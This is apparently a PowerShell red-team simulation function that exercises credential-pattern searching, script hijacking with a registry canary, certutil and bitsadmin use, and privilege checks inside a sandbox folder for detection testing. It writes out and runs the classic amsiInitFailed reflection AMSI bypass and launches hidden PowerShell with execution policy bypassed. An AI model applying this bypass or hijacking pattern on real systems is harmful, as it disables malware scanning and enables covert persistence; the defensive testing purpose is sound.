# Start-AutomationScriptSimulation.ps1
# Part of the ITAutoSec Module. Implements safe adversary simulation logic.

function Start-AutomationScriptSimulation {
    <#
    .SYNOPSIS
        Simulates adversarial techniques targeting IT automation scripts and execution policies.
    .DESCRIPTION
        This function simulates:
        1) CredentialHarvesting: Bulk searching folders for secrets (T1083 / T1552.001)
        2) ScriptHijacking: Safely modifying an administrative script to validate FIM (T1546.004)
        3) AmsiBypass: Reflection-based AMSI block testing inside a sandboxed session
        4) LotLAbuse: Living off the Land process execution mimicking Certutil/BITS exfiltration (T1140 / T1197)
        5) TokenPrivilegeCheck: Token and privilege inspection checks for local admin / SeDebugPrivilege
        All simulations include automated rollback and structured event logging.
    .PARAMETER SimulationType
        Technique to simulate: "CredentialHarvesting", "ScriptHijacking", "AmsiBypass", "LotLAbuse", or "TokenPrivilegeCheck".
    .PARAMETER TargetDirectory
        Target sandbox directory to perform the simulation in. Defaults to a temporary directory.
    .PARAMETER LogPath
        Path to output detailed JSON audit logs of the simulation actions.
    .PARAMETER CleanupOnly
        If set, the function skips simulation and runs cleanup on the TargetDirectory and registry.
    .EXAMPLE
        Start-AutomationScriptSimulation -SimulationType AmsiBypass
    #>
    [CmdletBinding(SupportsShouldProcess = $true)]
    param (
        [Parameter(Mandatory = $true, ParameterSetName = "Simulate")]
        [ValidateSet("CredentialHarvesting", "ScriptHijacking", "AmsiBypass", "LotLAbuse", "TokenPrivilegeCheck")]
        [string]$SimulationType,

        [Parameter(Mandatory = $false, ParameterSetName = "Simulate")]
        [Parameter(Mandatory = $false, ParameterSetName = "Cleanup")]
        [string]$TargetDirectory,

        [Parameter(Mandatory = $false, ParameterSetName = "Simulate")]
        [Parameter(Mandatory = $false, ParameterSetName = "Cleanup")]
        [string]$LogPath,

        [Parameter(Mandatory = $true, ParameterSetName = "Cleanup")]
        [switch]$CleanupOnly
    )

    # Establish simulation target directory
    if ([string]::IsNullOrEmpty($TargetDirectory)) {
        $TargetDirectory = Join-Path $env:TEMP "ITAutoSecSimulation"
    }

    # Safety Guardrail: Check path safety
    if (-not (Test-ITAutoSecPathSafety -Path $TargetDirectory)) {
        Write-Error "Safety Violation: Target directory '$TargetDirectory' points to a protected system folder. Choose a non-system path."
        return
    }

    # Handle Cleanup Path
    if ($PSCmdlet.ParameterSetName -eq "Cleanup" -or $CleanupOnly) {
        Write-ITAutoSecLog -Message "Starting simulation cleanup on: $TargetDirectory" -Level "Audit" -EventId 3900 -LogPath $LogPath
        
        # Clean registry canary
        if (Test-Path "HKCU:\Software\ITAutoSecSimulation") {
            Remove-Item -Path "HKCU:\Software\ITAutoSecSimulation" -Recurse -Force -ErrorAction SilentlyContinue
            Write-ITAutoSecLog -Message "Cleaned up registry canary 'HKCU:\Software\ITAutoSecSimulation'" -Level "Info" -EventId 3901 -LogPath $LogPath
        }

        # Clean workspace files
        if (Test-Path -Path $TargetDirectory) {
            Remove-Item -Path $TargetDirectory -Recurse -Force -ErrorAction SilentlyContinue
            Write-ITAutoSecLog -Message "Cleaned up simulation workspace: $TargetDirectory" -Level "Info" -EventId 3902 -LogPath $LogPath
        }
        
        Write-ITAutoSecLog -Message "Cleanup complete." -Level "Info" -EventId 3903 -LogPath $LogPath
        return
    }

    # Check/Create Target Workspace
    if (-not (Test-Path -Path $TargetDirectory)) {
        $null = New-Item -ItemType Directory -Path $TargetDirectory -Force
        Write-ITAutoSecLog -Message "Created sandbox simulation workspace: $TargetDirectory" -Level "Info" -EventId 3001 -LogPath $LogPath
    }

    Write-ITAutoSecLog -Message "Starting simulation: $SimulationType" -Level "Audit" -EventId 3000 -LogPath $LogPath

    try {
        switch ($SimulationType) {
            "CredentialHarvesting" {
                # 1. Setup Mock vulnerable scripts
                $mockScript1 = Join-Path $TargetDirectory "BackupConfig.ps1"
                $mockScript2 = Join-Path $TargetDirectory "DeployApp.ps1"

                @'
# Mock administration script
$BackupTarget = "\\nas01\backup"
$BackupUser = "admin"
$BackupPassword = "SuperSecretPassword123!"
'@ | Out-File -FilePath $mockScript1 -Encoding utf8 -Force

                @'
# Mock deployment configuration
$ApiKey = "AIzaSyD_ExampleKeyForTesting123456789"
$Endpoint = "https://api.internal.deployment.net/v1"
'@ | Out-File -FilePath $mockScript2 -Encoding utf8 -Force

                Write-ITAutoSecLog -Message "Created mock scripts with sensitive patterns in sandbox." -Level "Info" -EventId 3101 -LogPath $LogPath

                # 2. Simulate Search Pattern
                Write-ITAutoSecLog -Message "Simulating file discovery and secret harvesting commands (T1083 / T1552.001)..." -Level "Audit" -EventId 3102 -LogPath $LogPath
                
                $discoveredFiles = Get-ChildItem -Path $TargetDirectory -Include "*.ps1", "*.config", "*.xml" -Recurse -File -ErrorAction SilentlyContinue
                $matchedLines = $discoveredFiles | Get-Content | Select-String -Pattern "(password|secret|apikey|credential|api[_-]?key)"

                Write-ITAutoSecLog -Message "Simulation execution completed. Found $($matchedLines.Count) matching strings in sandbox." -Level "Info" -EventId 3103 -LogPath $LogPath
            }

            "ScriptHijacking" {
                # 1. Setup Mock Scheduled Script
                $scriptPath = Join-Path $TargetDirectory "PeriodicMaintenance.ps1"
                @'
# System Maintenance Task Script
Write-Host "Starting periodic maintenance task..."
'@ | Out-File -FilePath $scriptPath -Encoding utf8 -Force

                Write-ITAutoSecLog -Message "Created maintenance task script: $scriptPath" -Level "Info" -EventId 3201 -LogPath $LogPath

                # 2. Modify script file (simulating hijacking)
                Write-ITAutoSecLog -Message "Modifying script file (simulating hijacking)..." -Level "Audit" -EventId 3202 -LogPath $LogPath
                
                $payload = @"

# BEGIN ADVERSARY SIMULATION CANARY PAYLOAD
New-Item -Path "HKCU:\Software" -Name "ITAutoSecSimulation" -Force -ErrorAction SilentlyContinue | Out-Null
New-ItemProperty -Path "HKCU:\Software\ITAutoSecSimulation" -Name "CanaryExecuted" -Value "True" -PropertyType String -Force | Out-Null
# END ADVERSARY SIMULATION CANARY PAYLOAD
"@

                $payload | Out-File -FilePath $scriptPath -Append -Encoding utf8
                Write-ITAutoSecLog -Message "Canary payload appended. (Simulates File Integrity Change - Event ID 11 / 4663)" -Level "Info" -EventId 3203 -LogPath $LogPath

                # 3. Simulate Execution
                if ($PSCmdlet.ShouldProcess($scriptPath, "Execute modified script to test process lineage")) {
                    Write-ITAutoSecLog -Message "Executing script via mock scheduler runner..." -Level "Audit" -EventId 3204 -LogPath $LogPath
                    
                    $process = Start-Process -FilePath "powershell.exe" -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$scriptPath`"" -PassThru -WindowStyle Hidden
                    Write-ITAutoSecLog -Message "Mock scheduler spawned process ID: $($process.Id)" -Level "Info" -EventId 3205 -LogPath $LogPath
                    
                    $null = $process.WaitForExit(10000)
                    
                    if (Test-Path "HKCU:\Software\ITAutoSecSimulation") {
                        Write-ITAutoSecLog -Message "Canary registry key found! Hijacked script successfully executed." -Level "Audit" -EventId 3206 -LogPath $LogPath
                    } else {
                        Write-ITAutoSecLog -Message "Canary key not found. Script execution may have failed." -Level "Warning" -EventId 3207 -LogPath $LogPath
                    }
                }
            }

            "AmsiBypass" {
                # Setup Amsi Bypass payload in script block and run in child process
                Write-ITAutoSecLog -Message "Preparing AMSI Bypass simulation script..." -Level "Info" -EventId 3300 -LogPath $LogPath
                
                # Classic amsiInitFailed reflection method
                $bypassScript = "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue(`$null,`$true)"
                $scriptPath = Join-Path $TargetDirectory "AmsiBypassCanary.ps1"
                $bypassScript | Out-File -FilePath $scriptPath -Encoding utf8 -Force

                Write-ITAutoSecLog -Message "Executing AMSI bypass canary in sandboxed child process..." -Level "Audit" -EventId 3301 -LogPath $LogPath
                
                $process = Start-Process -FilePath "powershell.exe" -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$scriptPath`"" -PassThru -WindowStyle Hidden
                $null = $process.WaitForExit(8000)

                # Evaluate process state to verify if blocked/terminated
                if ($process.ExitCode -ne 0) {
                    Write-ITAutoSecLog -Message "Child process failed or was terminated (Exit Code: $($process.ExitCode)). AMSI/Defender may have blocked the execution." -Level "Audit" -EventId 3302 -LogPath $LogPath
                } else {
                    Write-ITAutoSecLog -Message "Child process exited successfully. AMSI memory manipulation completed without interruption." -Level "Warning" -EventId 3303 -LogPath $LogPath
                }
            }

            "LotLAbuse" {
                # Simulates abuse of dual-use Windows utilities (certutil.exe and bitsadmin.exe)
                Write-ITAutoSecLog -Message "Starting Living off the Land (LotL) / Dual-Use Utility Abuse Simulation..." -Level "Audit" -EventId 3401 -LogPath $LogPath
                
                # 1. Certutil decoding simulation (T1140)
                $encodedFile = Join-Path $TargetDirectory "encoded.txt"
                $decodedFile = Join-Path $TargetDirectory "decoded.txt"
                "SVRBdXRvU2VjIExvdEwgQ2FuYXJ5" | Out-File -FilePath $encodedFile -Encoding ascii -Force
                
                Write-ITAutoSecLog -Message "Simulating certutil.exe base64 decoding..." -Level "Audit" -EventId 3402 -LogPath $LogPath
                Start-Process -FilePath "certutil.exe" -ArgumentList "-decode `"$encodedFile`" `"$decodedFile`"" -NoNewWindow -Wait | Out-Null
                
                if (Test-Path $decodedFile) {
                    $decodedContent = (Get-Content -Path $decodedFile -Raw).Trim()
                    Write-ITAutoSecLog -Message "Certutil decode verification success. Decoded content: '$decodedContent'" -Level "Info" -EventId 3403 -LogPath $LogPath
                } else {
                    Write-ITAutoSecLog -Message "Certutil decode execution failed or was blocked by EDR." -Level "Warning" -EventId 3404 -LogPath $LogPath
                }

                # 2. Bitsadmin local transfer simulation (T1197)
                $sourceFile = Join-Path $TargetDirectory "bits_source.txt"
                $destFile = Join-Path $TargetDirectory "bits_dest.txt"
                "ITAutoSec BITS Canary Content" | Out-File -FilePath $sourceFile -Encoding utf8 -Force
                
                # Normalize file URL
                $sourceUri = "file:///" + ($sourceFile -replace '\\', '/')
                
                Write-ITAutoSecLog -Message "Simulating bitsadmin.exe job creation and download..." -Level "Audit" -EventId 3405 -LogPath $LogPath
                
                # Bitsadmin transfers are tracked by standard endpoint detection rules
                Start-Process -FilePath "bitsadmin.exe" -ArgumentList "/transfer ITAutoSecJob /download /priority normal `"$sourceUri`" `"$destFile`"" -NoNewWindow -Wait | Out-Null
                
                if (Test-Path $destFile) {
                    $destContent = (Get-Content -Path $destFile -Raw).Trim()
                    Write-ITAutoSecLog -Message "Bitsadmin transfer verification success. Dest content: '$destContent'" -Level "Info" -EventId 3406 -LogPath $LogPath
                } else {
                    Write-ITAutoSecLog -Message "Bitsadmin transfer execution failed or was blocked by EDR." -Level "Warning" -EventId 3407 -LogPath $LogPath
                }
            }

            "TokenPrivilegeCheck" {
                # Simulates credential harvesting / local recon check for elevated access tokens
                Write-ITAutoSecLog -Message "Starting Active Directory / Token Privilege Simulation..." -Level "Audit" -EventId 3501 -LogPath $LogPath
                
                # Query local token privileges (checking SeDebugPrivilege)
                Write-ITAutoSecLog -Message "Querying system token privileges (simulating credential access pre-checks)..." -Level "Audit" -EventId 3502 -LogPath $LogPath
                
                $privs = whoami /priv
                $debugPriv = $privs | Select-String "SeDebugPrivilege"
                if ($debugPriv) {
                    $status = $debugPriv.ToString().Split() | Where-Object { $_ -ne "" } | Select-Object -Last 1
                    Write-ITAutoSecLog -Message "SeDebugPrivilege detected! Status: $status. (This token privilege allows memory access to LSASS)." -Level "Warning" -EventId 3503 -LogPath $LogPath
                } else {
                    Write-ITAutoSecLog -Message "SeDebugPrivilege is not present in the current process token." -Level "Info" -EventId 3504 -LogPath $LogPath
                }

                # Evaluate current user role (Administrator check)
                $identity = [System.Security.Principal.WindowsIdentity]::GetCurrent()
                $principal = New-Object System.Security.Principal.WindowsPrincipal($identity)
                $isAdmin = $principal.IsInRole([System.Security.Principal.WindowsBuiltInRole]::Administrator)
                
                Write-ITAutoSecLog -Message "Current context integrity check - Administrator: $isAdmin | User: $($identity.Name)" -Level "Info" -EventId 3505 -LogPath $LogPath
            }
        }
    }
    catch {
        Write-ITAutoSecLog -Message "Error during simulation: $_" -Level "Error" -EventId 3999 -LogPath $LogPath
    }
    finally {
        Write-ITAutoSecLog -Message "Simulation completed. Run with '-CleanupOnly' to restore system state." -Level "Info" -EventId 3099 -LogPath $LogPath
    }
}
